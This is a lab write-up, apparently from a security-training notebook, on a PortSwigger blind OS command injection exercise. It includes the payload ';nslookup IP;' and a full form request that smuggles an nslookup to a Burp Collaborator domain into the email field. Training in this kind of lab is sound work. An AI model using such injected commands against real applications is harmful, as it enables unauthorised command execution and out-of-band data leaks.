---
title: "Blind Command Injection with OOB Exfiltration | PortSwigger"
description: >-
  Blind Command Injection with OOB Exfiltration notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: terminal
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Blind Command Injection with OOB Exfiltration

### Blind OS Command Injection with Out-of-band Interaction

{% embed URL="https://portswigger.net/web-security/os-command-injection/lab-blind-out-of-band" %}

This lab presents a vulnerability to injection of blind system commands into feedback functionality. /
The application executes a shell command built from user-supplied data. This execution is **asynchronous** and does not influence the response returned by the application.
It is not possible to redirect the output of the command to an accessible location. On the other hand, it is possible to cause **off-band interactions (OOB)** to an external domain.

The goal of the lab is to use this injection to force the application to perform a ** DNS** request to a Burp Collaborator domain.

#### **Approche**

`nslookup` is used to generate an outgoing query. /
The injection is done in one of the fields of the form, surrounding the order with `;` to break the original syntax.

Example of tested command:

```
nslookup
```

Payload injected:

<pre><code><strong>;nslookup IP;
</strong></code></pre>

If the injection works, we get the request on Burp Collaborator.

#### **Example of Complete Request**

{% code overflow="wrap" %}
```bash
csrf=2GdzmbhNzU7HHOj8pOZUwUfJ1s0EIbjP&name=test&email=test%40test.com.com;nslookup v51x9gtodb5n35252oddaichm8szgq4f.oastify.com;&subject=test&message=test.com
```
{% endcode %}

This payload triggers a DNS request to the controlled domain, confirming OOB blind injection.

<figure><img src="../../.gitbook/assets/image (313).png" alt=""><figcaption></figcaption></figure>
